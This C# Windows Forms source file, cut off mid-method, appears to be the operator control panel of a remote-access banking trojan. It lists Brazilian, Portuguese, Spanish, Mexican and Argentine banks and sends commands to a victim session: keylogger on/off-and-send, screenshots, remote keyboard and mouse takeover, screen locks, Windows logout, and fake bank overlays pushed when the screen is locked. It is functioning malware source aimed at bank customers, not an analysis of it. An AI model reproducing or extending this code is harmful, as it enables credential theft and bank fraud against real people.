#nullable disable
using System;
using System.Drawing;
using System.Windows.Forms;
using System.Collections.Generic;
using System.Linq;
using ExemploGrpc;

namespace ServidorScreenPanel
{
    public class BankControlPanel : Panel
    {
        private readonly ClientSession _session;
        private readonly MainForm _mainForm;
        private readonly ScreenViewerForm _screenViewerForm;

        private Panel _menuPanel;
        private Button _btnPais;
        private Button _btnTravaDestrava;
        private Button _btnTratamento24Horas;
        private Button _btnRecorte;
        private Button _btnMultiplosMonitores;
        private Button _btnFerramentas;
        private Button _btnSms03Valores;
        private Button _btnEncerrar;

        private ContextMenuStrip _menuPaises;
        private ContextMenuStrip _menuFerramentas;
        private ContextMenuStrip _menuMonitores;
        private ContextMenuStrip _menuTrava;

        private Panel _controlsPanel;
        private Label _lblCountryFlag;
        private ComboBox _cmbBancos;
        private ComboBox _cmbSecundario;
        private Button _btnToggleLock;
        private Button _btnLog;
        private Button _btnPrint;
        private Button _btnTelaFrente;
        private Button _btnTelaFuncao;
        private Button _btnExtension;

        private Panel _contentPanel;

        private string _selectedCountry = "BRASIL";
        private bool _lockEnabled = false;
        private bool _telaFrenteAtiva = false;
        private bool _telaFuncaoAtiva = false;

        private readonly Dictionary<string, List<BankInfo>> _bancosPorPais = new Dictionary<string, List<BankInfo>>
        {
            {
                "BRASIL", new List<BankInfo>
                {
                    // Principais
                    new BankInfo { Code = "BB", Name = "Banco do Brasil", FlagCode = "BR" },
                    new BankInfo { Code = "BRADESCO", Name = "Bradesco", FlagCode = "BR" },
                    new BankInfo { Code = "CEF", Name = "Caixa Econômica Federal", FlagCode = "BR" },
                    new BankInfo { Code = "ITAU", Name = "Itaú", FlagCode = "BR" },
                    new BankInfo { Code = "SANTANDER", Name = "Santander", FlagCode = "BR" },
                    new BankInfo { Code = "SICOOB", Name = "Sicoob", FlagCode = "BR" },
                    new BankInfo { Code = "SICREDI", Name = "Sicredi", FlagCode = "BR" },
                    // Extras
                    new BankInfo { Code = "NUBANK", Name = "Nubank", FlagCode = "BR" },
                    new BankInfo { Code = "INTER", Name = "Banco Inter", FlagCode = "BR" },
                    new BankInfo { Code = "BANRISUL", Name = "Banrisul", FlagCode = "BR" },
                    new BankInfo { Code = "ORIGINAL", Name = "Banco Original", FlagCode = "BR" },
                    new BankInfo { Code = "SAFRA", Name = "Banco Safra", FlagCode = "BR" },
                    new BankInfo { Code = "UNICRED", Name = "Unicred", FlagCode = "BR" },
                    new BankInfo { Code = "UNIPRIME", Name = "Uniprime", FlagCode = "BR" },
                    new BankInfo { Code = "BNB", Name = "Banco do Nordeste", FlagCode = "BR" },
                    new BankInfo { Code = "BANESE", Name = "Banese", FlagCode = "BR" },
                    new BankInfo { Code = "BANESTES", Name = "Banestes", FlagCode = "BR" },
                    new BankInfo { Code = "BASA", Name = "Banco da Amazônia", FlagCode = "BR" },
                    new BankInfo { Code = "BRB", Name = "BRB - Banco de Brasília", FlagCode = "BR" },
                    new BankInfo { Code = "DAYCOVAL", Name = "Daycoval", FlagCode = "BR" },
                    new BankInfo { Code = "BV", Name = "Banco BV", FlagCode = "BR" },
                    new BankInfo { Code = "BMG", Name = "Banco BMG", FlagCode = "BR" },
                    new BankInfo { Code = "ALFA", Name = "Banco Alfa", FlagCode = "BR" },
                    new BankInfo { Code = "PINE", Name = "Banco Pine", FlagCode = "BR" },
                    new BankInfo { Code = "TRIBANCO", Name = "Tribanco", FlagCode = "BR" },
                    new BankInfo { Code = "PAULISTA", Name = "Banco Paulista", FlagCode = "BR" },
                    new BankInfo { Code = "MERCANTIL", Name = "Banco Mercantil", FlagCode = "BR" },
                    new BankInfo { Code = "TOPAZIO", Name = "Banco Topázio", FlagCode = "BR" },
                    new BankInfo { Code = "BIB", Name = "Banco Industrial", FlagCode = "BR" },
                    new BankInfo { Code = "CETELEM", Name = "Cetelem", FlagCode = "BR" },
                    new BankInfo { Code = "NBC", Name = "NBC Bank", FlagCode = "BR" },
                    new BankInfo { Code = "COOPERATIVA", Name = "Cooperativa de Crédito", FlagCode = "BR" },
                    new BankInfo { Code = "VIACREDI", Name = "Viacredi", FlagCode = "BR" },
                    new BankInfo { Code = "CELCOIN", Name = "Celcoin", FlagCode = "BR" },
                    new BankInfo { Code = "STARKBANK", Name = "Stark Bank", FlagCode = "BR" },
                    new BankInfo { Code = "CLARA", Name = "Clara", FlagCode = "BR" },
                    new BankInfo { Code = "MENTORE", Name = "Mentor Bank", FlagCode = "BR" },
                    new BankInfo { Code = "CONTASIMPLES", Name = "Conta Simples", FlagCode = "BR" },
                    new BankInfo { Code = "PARABANK", Name = "Para Bank", FlagCode = "BR" },
                    new BankInfo { Code = "BISONBANK", Name = "Bison Bank", FlagCode = "BR" },
                    new BankInfo { Code = "TRAMPAY", Name = "Trampay", FlagCode = "BR" },
                    new BankInfo { Code = "B9D", Name = "B9D", FlagCode = "BR" },
                    new BankInfo { Code = "CONDOCONTA", Name = "Condo Conta", FlagCode = "BR" },
                    new BankInfo { Code = "GRAFENO", Name = "Grafeno", FlagCode = "BR" },
                    new BankInfo { Code = "BANCOSUB", Name = "Banco Sub", FlagCode = "BR" },
                    new BankInfo { Code = "MLIVRO", Name = "Mercado Livre", FlagCode = "BR" },
                    new BankInfo { Code = "MPAGO", Name = "Mercado Pago", FlagCode = "BR" },
                }
            },
            {
                "PORTUGAL", new List<BankInfo>
                {
                    new BankInfo { Code = "CGD", Name = "Caixa Geral de Depósitos", FlagCode = "PT" },
                    new BankInfo { Code = "MILLENNIUM", Name = "Millennium BCP", FlagCode = "PT" },
                    new BankInfo { Code = "SANTANDER_PT", Name = "Santander Portugal", FlagCode = "PT" },
                }
            },
            {
                "ESPANHA", new List<BankInfo>
                {
                    new BankInfo { Code = "BBVA", Name = "BBVA", FlagCode = "ES" },
                    new BankInfo { Code = "SANTANDER_ES", Name = "Santander España", FlagCode = "ES" },
                    new BankInfo { Code = "SABADELL", Name = "Banco Sabadell", FlagCode = "ES" },
                }
            },
            {
                "MEXICO", new List<BankInfo>
                {
                    new BankInfo { Code = "BANAMEX", Name = "Banamex", FlagCode = "MX" },
                    new BankInfo { Code = "SANTANDER_MX", Name = "Santander México", FlagCode = "MX" },
                    new BankInfo { Code = "BANORTE", Name = "Banorte", FlagCode = "MX" },
                }
            },
            {
                "ARGENTINA", new List<BankInfo>
                {
                    new BankInfo { Code = "BANCO_NACION", Name = "Banco de la Nación", FlagCode = "AR" },
                    new BankInfo { Code = "BANCO_PROVINCIA", Name = "Banco Provincia", FlagCode = "AR" },
                    new BankInfo { Code = "SANTANDER_AR", Name = "Santander Argentina", FlagCode = "AR" },
                }
            }
        };

        private readonly Dictionary<string, string> _countryFlags = new Dictionary<string, string>
        {
            { "BRASIL", "BR" },
            { "PORTUGAL", "PT" },
            { "ESPANHA", "ES" },
            { "MEXICO", "MX" },
            { "ARGENTINA", "AR" },
        };

        private readonly Dictionary<string, Color> _countryColors = new Dictionary<string, Color>
        {
            { "BRASIL", Color.FromArgb(0, 156, 73) },      // Verde da bandeira
            { "PORTUGAL", Color.FromArgb(51, 102, 0) },    // Verde escuro
            { "ESPANHA", Color.FromArgb(255, 196, 0) },    // Amarelo da bandeira
            { "MEXICO", Color.FromArgb(206, 17, 38) },     // Vermelho da bandeira
            { "ARGENTINA", Color.FromArgb(118, 181, 255) }, // Azul da bandeira
        };

        public BankControlPanel(ClientSession session, MainForm mainForm, ScreenViewerForm screenViewerForm = null)
        {
            _session = session;
            _mainForm = mainForm;
            _screenViewerForm = screenViewerForm;
            InitializeComponent();
        }

        private void InitializeComponent()
        {
            this.BackColor = Color.FromArgb(240, 240, 240);
            this.AutoSize = false;
            this.Visible = true;
            this.BorderStyle = BorderStyle.None;
            this.Height = 250;

            // MENU HORIZONTAL COM ABAS
            _menuPanel = new Panel
            {
                BackColor = Color.FromArgb(230, 230, 230),
                Height = 35,
                Dock = DockStyle.Top,
                BorderStyle = BorderStyle.FixedSingle
            };

            int menuX = 5;
            const int menuButtonWidth = 140;
            const int menuButtonHeight = 30;
            const int menuSpacing = 2;

            _btnPais = CreateMenuButton("PAÍS", menuX, menuButtonHeight, menuButtonWidth);
            _btnPais.Click += BtnPais_Click;
            _menuPanel.Controls.Add(_btnPais);
            menuX += menuButtonWidth + menuSpacing;

            _btnTravaDestrava = CreateMenuButton("TRAVA/DESTRAVAⅡ", menuX, menuButtonHeight, 150);
            _btnTravaDestrava.Click += BtnTrava_Click;
            _menuPanel.Controls.Add(_btnTravaDestrava);
            menuX += 150 + menuSpacing;

            _btnTratamento24Horas = CreateMenuButton("TRATAMENTO 24HORAS", menuX, menuButtonHeight, 160);
            _btnTratamento24Horas.Click += (s, e) => SelectTab("TRATAMENTO");
            _menuPanel.Controls.Add(_btnTratamento24Horas);
            menuX += 160 + menuSpacing;

            _btnRecorte = CreateMenuButton("RECORTE", menuX, menuButtonHeight, menuButtonWidth);
            _btnRecorte.Click += (s, e) => SelectTab("RECORTE");
            _menuPanel.Controls.Add(_btnRecorte);
            menuX += menuButtonWidth + menuSpacing;

            _btnMultiplosMonitores = CreateMenuButton("MÚLTIPLOS MONITORES", menuX, menuButtonHeight, 160);
            _btnMultiplosMonitores.Click += BtnMonitores_Click;
            _menuPanel.Controls.Add(_btnMultiplosMonitores);
            menuX += 160 + menuSpacing;

            _btnFerramentas = CreateMenuButton("FERRAMENTAS", menuX, menuButtonHeight, 140);
            _btnFerramentas.Click += BtnFerramentas_Click;
            _menuPanel.Controls.Add(_btnFerramentas);
            menuX += 140 + menuSpacing;

            _btnSms03Valores = CreateMenuButton("SMS 03 VALORES", menuX, menuButtonHeight, 140);
            _btnSms03Valores.Click += (s, e) => SelectTab("SMS");
            _menuPanel.Controls.Add(_btnSms03Valores);
            menuX += 140 + menuSpacing;

            _btnEncerrar = CreateMenuButton("ENCERRAR", menuX, menuButtonHeight, menuButtonWidth);
            _btnEncerrar.BackColor = Color.FromArgb(200, 50, 50);
            _btnEncerrar.ForeColor = Color.White;
            _btnEncerrar.Click += (s, e) => _screenViewerForm?.Close();
            _menuPanel.Controls.Add(_btnEncerrar);

            // BARRA DE CONTROLES
            _controlsPanel = new Panel
            {
                BackColor = Color.FromArgb(250, 250, 250),
                Height = 60,
                Dock = DockStyle.Top,
                BorderStyle = BorderStyle.FixedSingle,
                AutoScroll = true
            };

            int controlX = 10;
            const int controlY = 5;
            const int controlHeight = 35;

            _lblCountryFlag = new Label
            {
                Text = "BR",
                Left = controlX,
                Top = controlY,
                Width = 50,
                Height = controlHeight,
                Font = new Font("Arial", 12, FontStyle.Bold),
                TextAlign = ContentAlignment.MiddleCenter,
                AutoSize = false,
                BackColor = Color.FromArgb(0, 156, 73),
                ForeColor = Color.White,
                BorderStyle = BorderStyle.None
            };
            _controlsPanel.Controls.Add(_lblCountryFlag);
            controlX += 60;

            _cmbBancos = new ComboBox
            {
                Left = controlX,
                Top = controlY,
                Width = 200,
                Height = controlHeight,
                DropDownStyle = ComboBoxStyle.DropDownList,
                BackColor = Color.White,
                ForeColor = Color.Black
            };
            _cmbBancos.SelectedIndexChanged += CmbBancos_SelectedIndexChanged;
            _controlsPanel.Controls.Add(_cmbBancos);
            controlX += 210;

            _cmbSecundario = new ComboBox
            {
                Left = controlX,
                Top = controlY,
                Width = 200,
                Height = controlHeight,
                DropDownStyle = ComboBoxStyle.DropDownList,
                BackColor = Color.White,
                ForeColor = Color.Black
            };
            _cmbSecundario.Items.AddRange(new[] { "Opção 1", "Opção 2", "Opção 3" });
            _controlsPanel.Controls.Add(_cmbSecundario);
            controlX += 210;

            // Separator
            _controlsPanel.Controls.Add(new Label { Left = controlX, Top = controlY, Width = 1, Height = controlHeight, BackColor = Color.Gray });
            controlX += 10;

            // Toggle Lock Button
            _btnToggleLock = CreateRoundedButton("🔓 Destravado", controlX, controlY, 130, controlHeight);
            _btnToggleLock.BackColor = Color.FromArgb(50, 200, 50);
            _btnToggleLock.Click += BtnToggleLock_Click;
            _controlsPanel.Controls.Add(_btnToggleLock);
            controlX += 140;

            // Separator
            _controlsPanel.Controls.Add(new Label { Left = controlX, Top = controlY, Width = 1, Height = controlHeight, BackColor = Color.Gray });
            controlX += 10;

            _btnLog = CreateRoundedButton("LOG", controlX, controlY, 70, controlHeight);
            _btnLog.Click += BtnLog_Click;
            _controlsPanel.Controls.Add(_btnLog);
            controlX += 80;

            _btnPrint = CreateRoundedButton("Print", controlX, controlY, 70, controlHeight);
            _btnPrint.Click += BtnPrint_Click;
            _controlsPanel.Controls.Add(_btnPrint);
            controlX += 80;

            _btnTelaFrente = CreateRoundedButton("🖥️ Frente", controlX, controlY, 100, controlHeight);
            _btnTelaFrente.Click += BtnTelaFrente_Click;
            _controlsPanel.Controls.Add(_btnTelaFrente);
            controlX += 110;

            _btnTelaFuncao = CreateRoundedButton("👁️ Função", controlX, controlY, 100, controlHeight);
            _btnTelaFuncao.Click += BtnTelaFuncao_Click;
            _controlsPanel.Controls.Add(_btnTelaFuncao);
            controlX += 110;

            _btnExtension = CreateRoundedButton("Extension", controlX, controlY, 90, controlHeight);
            _btnExtension.Click += BtnExtension_Click;
            _controlsPanel.Controls.Add(_btnExtension);

            this.Controls.Add(_controlsPanel);
            this.Controls.Add(_menuPanel);

            InitializeMenus();
            UpdateComboBoxBancos();
        }

        private void InitializeMenus()
        {
            // Menu de Países
            _menuPaises = new ContextMenuStrip
            {
                BackColor = Color.FromArgb(45, 45, 48),
                ForeColor = Color.White,
                Renderer = new DarkMenuRenderer()
            };

            AddMenuItemPais("BRASIL");
            AddMenuItemPais("PORTUGAL");
            AddMenuItemPais("ESPANHA");
            AddMenuItemPais("MEXICO");
            AddMenuItemPais("ARGENTINA");

            // Menu de Trava/Destrava
            _menuTrava = new ContextMenuStrip
            {
                BackColor = Color.FromArgb(45, 45, 48),
                ForeColor = Color.White,
                Renderer = new DarkMenuRenderer()
            };

            var itemTrava = new ToolStripMenuItem { Text = "🔒 Travar", ForeColor = Color.Green };
            itemTrava.Click += (s, e) => 
            {
                try { SetLockState(true); }
                catch (Exception ex) { MessageBox.Show($"Erro: {ex.Message}"); }
            };
            _menuTrava.Items.Add(itemTrava);

            var itemDestrava = new ToolStripMenuItem { Text = "🔓 Destravar", ForeColor = Color.Red };
            itemDestrava.Click += (s, e) => 
            {
                try { SetLockState(false); }
                catch (Exception ex) { MessageBox.Show($"Erro: {ex.Message}"); }
            };
            _menuTrava.Items.Add(itemDestrava);

            // Menu de Monitores
            _menuMonitores = new ContextMenuStrip
            {
                BackColor = Color.FromArgb(45, 45, 48),
                ForeColor = Color.White,
                Renderer = new DarkMenuRenderer()
            };

            int numMonitors = _session?.MonitorsCount ?? 1;
            if (numMonitors <= 0) numMonitors = 1;

            for (int i = 0; i < numMonitors; i++)
            {
                var item = new ToolStripMenuItem { Text = $"Monitor {i + 1} (padrão)", ForeColor = Color.White };
                int idx = i;
                item.Click += (s, e) => SafeExecuteCommand($"SELECT_MONITOR_{idx}");
                _menuMonitores.Items.Add(item);
            }

            // Menu de Ferramentas (UNIFICADO: Controles Diversos + Ferramentas Avançadas)
            _menuFerramentas = new ContextMenuStrip
            {
                BackColor = Color.FromArgb(45, 45, 48),
                ForeColor = Color.White,
                Renderer = new DarkMenuRenderer()
            };

            // ========== SEÇÃO 1: CONTROLES DIVERSOS ==========
            var controlsGroupItem = new ToolStripMenuItem
            {
                Text = "⚙️ CONTROLES DIVERSOS",
                ForeColor = Color.Cyan,
                Font = new Font("Arial", 10, FontStyle.Bold),
                Enabled = false
            };
            _menuFerramentas.Items.Add(controlsGroupItem);

            // Cursor
            var cursorItem = new ToolStripMenuItem { Text = "👁️ Cursor", ForeColor = Color.White };
            var cursorShow = new ToolStripMenuItem { Text = "Mostrar", ForeColor = Color.White };
            cursorShow.Click += (s, e) => SafeExecuteCommand("CURSOR_SHOW");
            cursorItem.DropDownItems.Add(cursorShow);
            
            var cursorHide = new ToolStripMenuItem { Text = "Esconder", ForeColor = Color.White };
            cursorHide.Click += (s, e) => SafeExecuteCommand("CURSOR_HIDE");
            cursorItem.DropDownItems.Add(cursorHide);
            _menuFerramentas.Items.Add(cursorItem);

            // Keylogger
            var keyloggerItem = new ToolStripMenuItem { Text = "🔤 Keylogger", ForeColor = Color.White };
            var keyOn = new ToolStripMenuItem { Text = "Ativar", ForeColor = Color.White };
            keyOn.Click += (s, e) => SafeExecuteCommand("KEYLOGGER_ON");
            keyloggerItem.DropDownItems.Add(keyOn);
            
            var keyOff = new ToolStripMenuItem { Text = "Desativar + Enviar", ForeColor = Color.White };
            keyOff.Click += (s, e) => SafeExecuteCommand("KEYLOGGER_OFF");
            keyloggerItem.DropDownItems.Add(keyOff);
            
            var keyClose = new ToolStripMenuItem { Text = "Fechar Janela", ForeColor = Color.White };
            keyClose.Click += (s, e) => SafeExecuteCommand("KEYLOGGER_CLOSE");
            keyloggerItem.DropDownItems.Add(keyClose);
            _menuFerramentas.Items.Add(keyloggerItem);

            // Movimento de Mouse
            var mouseMovItem = new ToolStripMenuItem { Text = "🖱️ Movimento de Mouse", ForeColor = Color.White };
            var mousePermit = new ToolStripMenuItem { Text = "Permitir", ForeColor = Color.White };
            mousePermit.Click += (s, e) => SafeExecuteCommand("MOUSE_ON");
            mouseMovItem.DropDownItems.Add(mousePermit);
            
            var mouseBlock = new ToolStripMenuItem { Text = "Bloquear", ForeColor = Color.White };
            mouseBlock.Click += (s, e) => SafeExecuteCommand("MOUSE_OFF");
            mouseMovItem.DropDownItems.Add(mouseBlock);
            _menuFerramentas.Items.Add(mouseMovItem);

            // Bloqueios
            var blockItem = new ToolStripMenuItem { Text = "🔐 Bloqueios", ForeColor = Color.White };
            var block24h = new ToolStripMenuItem { Text = "🔒 Bloquear por Dia", ForeColor = Color.Red };
            block24h.Click += (s, e) =>
            {
                SafeExecuteCommand("LOCK_24H");
                _lockEnabled = true;
                _btnToggleLock.Text = "🔒 Travado";
                _btnToggleLock.BackColor = Color.FromArgb(200, 50, 50);
            };
            blockItem.DropDownItems.Add(block24h);
            
            var blockTotal = new ToolStripMenuItem { Text = "🔒 Bloquear Total", ForeColor = Color.Red };
            blockTotal.Click += (s, e) =>
            {
                SafeExecuteCommand("LOCK_TOTAL");
                _lockEnabled = true;
                _btnToggleLock.Text = "🔒 Travado";
                _btnToggleLock.BackColor = Color.FromArgb(200, 50, 50);
            };
            blockItem.DropDownItems.Add(blockTotal);
            _menuFerramentas.Items.Add(blockItem);

            // Sistema
            var sysItem = new ToolStripMenuItem { Text = "⚡ Sistema", ForeColor = Color.White };
            var logout = new ToolStripMenuItem { Text = "Deslogar Windows", ForeColor = Color.White };
            logout.Click += (s, e) => SafeExecuteCommand("LOGOUT_WINDOWS");
            sysItem.DropDownItems.Add(logout);
            
            var restart = new ToolStripMenuItem { Text = "Reiniciar Sessão", ForeColor = Color.White };
            restart.Click += (s, e) => SafeExecuteCommand("RESTART_SESSION");
            sysItem.DropDownItems.Add(restart);
            
            var disconnect = new ToolStripMenuItem { Text = "Desconectar & Limpar", ForeColor = Color.White };
            disconnect.Click += (s, e) => SafeExecuteCommand("DISCONNECT_CLEAN");
            sysItem.DropDownItems.Add(disconnect);
            _menuFerramentas.Items.Add(sysItem);

            _menuFerramentas.Items.Add(new ToolStripSeparator { ForeColor = Color.Gray });

            // ========== SEÇÃO 2: FERRAMENTAS AVANÇADAS ==========
            var toolsGroupItem = new ToolStripMenuItem
            {
                Text = "🔧 FERRAMENTAS AVANÇADAS",
                ForeColor = Color.Yellow,
                Font = new Font("Arial", 10, FontStyle.Bold),
                Enabled = false
            };
            _menuFerramentas.Items.Add(toolsGroupItem);

            // Enviar Mensagem
            var messageItem = new ToolStripMenuItem
            {
                Text = "💬 Enviar Mensagem",
                ToolTipText = "Enviar mensagem popup para cliente",
                ForeColor = Color.White
            };
            messageItem.Click += (s, e) => ShowMessageDialog();
            _menuFerramentas.Items.Add(messageItem);

            // Teclado (controle remoto)
            var teclRemoteItem = new ToolStripMenuItem { Text = "⌨️ Teclado (Remoto)", ForeColor = Color.White };
            var teclRemoteOn = new ToolStripMenuItem { Text = "✓ Ativar", ForeColor = Color.White };
            teclRemoteOn.Click += (s, e) => SafeExecuteCommand("KEYBOARD_ON");
            teclRemoteItem.DropDownItems.Add(teclRemoteOn);
            
            var teclRemoteOff = new ToolStripMenuItem { Text = "✗ Desativar", ForeColor = Color.White };
            teclRemoteOff.Click += (s, e) => SafeExecuteCommand("KEYBOARD_OFF");
            teclRemoteItem.DropDownItems.Add(teclRemoteOff);
            _menuFerramentas.Items.Add(teclRemoteItem);

            // Mouse (controle remoto)
            var mouseRemoteItem = new ToolStripMenuItem { Text = "🖱️ Mouse (Remoto)", ForeColor = Color.White };
            var mouseRemoteOn = new ToolStripMenuItem { Text = "✓ Ativar", ForeColor = Color.White };
            mouseRemoteOn.Click += (s, e) => SafeExecuteCommand("MOUSE_ON");
            mouseRemoteItem.DropDownItems.Add(mouseRemoteOn);
            
            var mouseRemoteOff = new ToolStripMenuItem { Text = "✗ Desativar", ForeColor = Color.White };
            mouseRemoteOff.Click += (s, e) => SafeExecuteCommand("MOUSE_OFF");
            mouseRemoteItem.DropDownItems.Add(mouseRemoteOff);
            _menuFerramentas.Items.Add(mouseRemoteItem);

            // Print da tela
            var printItem = new ToolStripMenuItem { Text = "📸 Print", ForeColor = Color.White };
            printItem.Click += (s, e) => SafeExecuteCommand("TAKE_SCREENSHOT");
            _menuFerramentas.Items.Add(printItem);

            // Múltiplos Monitores
            var monitoresItem = new ToolStripMenuItem { Text = "🖥️ Múltiplos Monitores", ForeColor = Color.White };
            if (_session != null && _session.MonitorsCount > 1)
            {
                int monitorCount = _session.MonitorsCount > 0 ? _session.MonitorsCount : 1;
                for (int i = 0; i < monitorCount; i++)
                {
                    var monitorItem = new ToolStripMenuItem
                    {
                        Text = $"Monitor {i + 1}",
                        ForeColor = Color.White
                    };
                    int monitorIndex = i;
                    monitorItem.Click += (s, e) => SafeExecuteCommand($"SELECT_MONITOR_{monitorIndex}");
                    monitoresItem.DropDownItems.Add(monitorItem);
                }
            }
            else
            {
                var noMonitors = new ToolStripMenuItem { Text = "Apenas 1 monitor", Enabled = false, ForeColor = Color.Gray };
                monitoresItem.DropDownItems.Add(noMonitors);
            }
            _menuFerramentas.Items.Add(monitoresItem);
        }

        private void AddMenuItemPais(string country)
        {
            var item = new ToolStripMenuItem 
            { 
                Text = $"[{_countryFlags[country]}] {country}", 
                ForeColor = Color.White 
            };
            item.Click += (s, e) => SelectCountry(country);
            _menuPaises.Items.Add(item);
        }

        private Button CreateMenuButton(string text, int x, int height, int width)
        {
            var btn = new Button
            {
                Text = text,
                Left = x,
                Top = 2,
                Width = width,
                Height = height,
                BackColor = Color.FromArgb(200, 200, 200),
                ForeColor = Color.Black,
                FlatStyle = FlatStyle.Flat
            };
            btn.FlatAppearance.BorderSize = 1;
            return btn;
        }

        private Button CreateControlButton(string text, int x, int y, int width, int height)
        {
            var btn = new Button
            {
                Text = text,
                Left = x,
                Top = y,
                Width = width,
                Height = height,
                BackColor = Color.FromArgb(200, 200, 200),
                ForeColor = Color.Black,
                FlatStyle = FlatStyle.Flat
            };
            btn.FlatAppearance.BorderSize = 1;
            return btn;
        }

        private Button CreateRoundedButton(string text, int x, int y, int width, int height)
        {
            var btn = new Button
            {
                Text = text,
                Left = x,
                Top = y,
                Width = width,
                Height = height,
                BackColor = Color.FromArgb(200, 200, 200),
                ForeColor = Color.Black,
                FlatStyle = FlatStyle.Flat,
                Font = new Font("Arial", 9)
            };
            btn.FlatAppearance.BorderSize = 1;
            btn.FlatAppearance.BorderColor = Color.FromArgb(100, 100, 100);
            btn.AutoSize = false;
            return btn;
        }

        private void BtnPais_Click(object sender, EventArgs e)
        {
            try
            {
                if (_menuPaises != null && _btnPais != null)
                    _menuPaises.Show(_btnPais, new Point(0, _btnPais.Height));
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[UI] Erro em BtnPais_Click: {ex.Message}");
                MessageBox.Show($"Erro ao exibir menu: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void BtnTrava_Click(object sender, EventArgs e)
        {
            try
            {
                if (_menuTrava != null && _btnTravaDestrava != null)
                    _menuTrava.Show(_btnTravaDestrava, new Point(0, _btnTravaDestrava.Height));
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[UI] Erro em BtnTrava_Click: {ex.Message}");
                MessageBox.Show($"Erro ao exibir menu: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void BtnMonitores_Click(object sender, EventArgs e)
        {
            try
            {
                if (_menuMonitores != null)
                    _menuMonitores.Show(_btnMultiplosMonitores, new Point(0, _btnMultiplosMonitores.Height));
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[UI] Erro em BtnMonitores_Click: {ex.Message}");
                MessageBox.Show($"Erro ao exibir menu: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void BtnFerramentas_Click(object sender, EventArgs e)
        {
            try
            {
                if (_menuFerramentas != null)
                    _menuFerramentas.Show(_btnFerramentas, new Point(0, _btnFerramentas.Height));
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[UI] Erro em BtnFerramentas_Click: {ex.Message}");
                MessageBox.Show($"Erro ao exibir menu: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void BtnToggleLock_Click(object sender, EventArgs e)
        {
            try
            {
                if (_menuTrava != null && _btnToggleLock != null)
                    _menuTrava.Show(_btnToggleLock, new Point(0, _btnToggleLock.Height));
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[UI] Erro em BtnToggleLock_Click: {ex.Message}");
                MessageBox.Show($"Erro ao exibir menu: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void SelectCountry(string country)
        {
            _selectedCountry = country;
            _lblCountryFlag.Text = _countryFlags[country];
            _lblCountryFlag.BackColor = _countryColors[country];
            UpdateComboBoxBancos();
        }

        private void SetLockState(bool locked)
        {
            _lockEnabled = locked;
            if (locked)
            {
                _btnToggleLock.Text = "🔒 Travado";
                _btnToggleLock.BackColor = Color.FromArgb(200, 50, 50);
                SafeExecuteCommand("ENABLE_LOCK");
                
                // Enviar overlay do banco selecionado quando travar
                if (_cmbBancos.SelectedIndex >= 0)
                {
                    string bancoSelecionado = _cmbBancos.SelectedItem?.ToString() ?? "";
                    if (!string.IsNullOrEmpty(bancoSelecionado) && 
                        _bancosPorPais.TryGetValue(_selectedCountry, out var bancos))
                    {
                        var banco = bancos.FirstOrDefault(b => b.Name == bancoSelecionado);
                        if (banco != null)
                        {
                            string overlayCommand = GetBankOverlayCommand(banco.Code);
                            if (!string.IsNullOrEmpty(overlayCommand))
                            {
                                SafeExecuteCommand(overlayCommand);
                                System.Diagnostics.Debug.WriteLine($"[LOCK-OVERLAY] Enviando overlay: {overlayCommand}");
                            }
                        }
                    }
                }
            }
            else
            {
                _btnToggleLock.Text = "🔓 Destravado";
                _btnToggleLock.BackColor = Color.FromArgb(50, 200, 50);
                SafeExecuteCommand("DISABLE_LOCK");
                
                // Fechar overlay quando destravar
                SafeExecuteCommand("CLOSE_OVERLAY");
                System.Diagnostics.Debug.WriteLine($"[LOCK-OVERLAY] Fechando overlay");
            }
        }

        private void UpdateComboBoxBancos()
        {
            _cmbBancos.Items.Clear();

            if (_bancosPorPais.TryGetValue(_selectedCountry, out var bancos))
            {
                foreach (var banco in bancos.OrderBy(b => b.Name))
                {
                    _cmbBancos.Items.Add(banco.Name);
                }
            }

            if (_cmbBancos.Items.Count > 0)
                _cmbBancos.SelectedIndex = 0;
        }

        private void SelectTab(string tabName)
        {
            try
            {
                ResetMenuButtonColors();
                
                // Se _contentPanel é nulo, apenas retorna (foi removido da UI)
                if (_contentPanel == null)
                    return;
                    
                _contentPanel.Controls.Clear();

                switch (tabName)
                {
                    case "PAIS":
                        _btnPais.BackColor = Color.FromArgb(100, 150, 255);
                        _contentPanel.Controls.Add(new Label { Text = "Clique em PAÍS para selecionar o país", Left = 10, Top = 10, AutoSize = true });
                        break;
                    case "TRATAMENTO":
                        _btnTratamento24Horas.BackColor = Color.FromArgb(100, 150, 255);
                        _contentPanel.Controls.Add(new Label { Text = "Tratamento 24 Horas", Left = 10, Top = 10, AutoSize = true });
                        break;
                    case "RECORTE":
                        _btnRecorte.BackColor = Color.FromArgb(100, 150, 255);
                        _contentPanel.Controls.Add(new Label { Text = "Recorte", Left = 10, Top = 10, AutoSize = true });
                        break;
                    case "SMS":
                        _btnSms03Valores.BackColor = Color.FromArgb(100, 150, 255);
                        _contentPanel.Controls.Add(new Label { Text = "SMS 03 Valores", Left = 10, Top = 10, AutoSize = true });
                        break;
                    case "ENCERRAR":
                        _btnEncerrar.BackColor = Color.FromArgb(150, 50, 50);
                        _contentPanel.Controls.Add(new Label { Text = "Clique em ENCERRAR para finalizar a sessão", Left = 10, Top = 10, AutoSize = true, ForeColor = Color.Red });
                        break;
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[SelectTab] Erro ao selecionar aba: {ex.Message}");
            }
        }

        private void ResetMenuButtonColors()
        {
            _btnPais.BackColor = Color.FromArgb(200, 200, 200);
            _btnTravaDestrava.BackColor = Color.FromArgb(200, 200, 200);
            _btnTratamento24Horas.BackColor = Color.FromArgb(200, 200, 200);
            _btnRecorte.BackColor = Color.FromArgb(200, 200, 200);
            _btnMultiplosMonitores.BackColor = Color.FromArgb(200, 200, 200);
            _btnFerramentas.BackColor = Color.FromArgb(200, 200, 200);
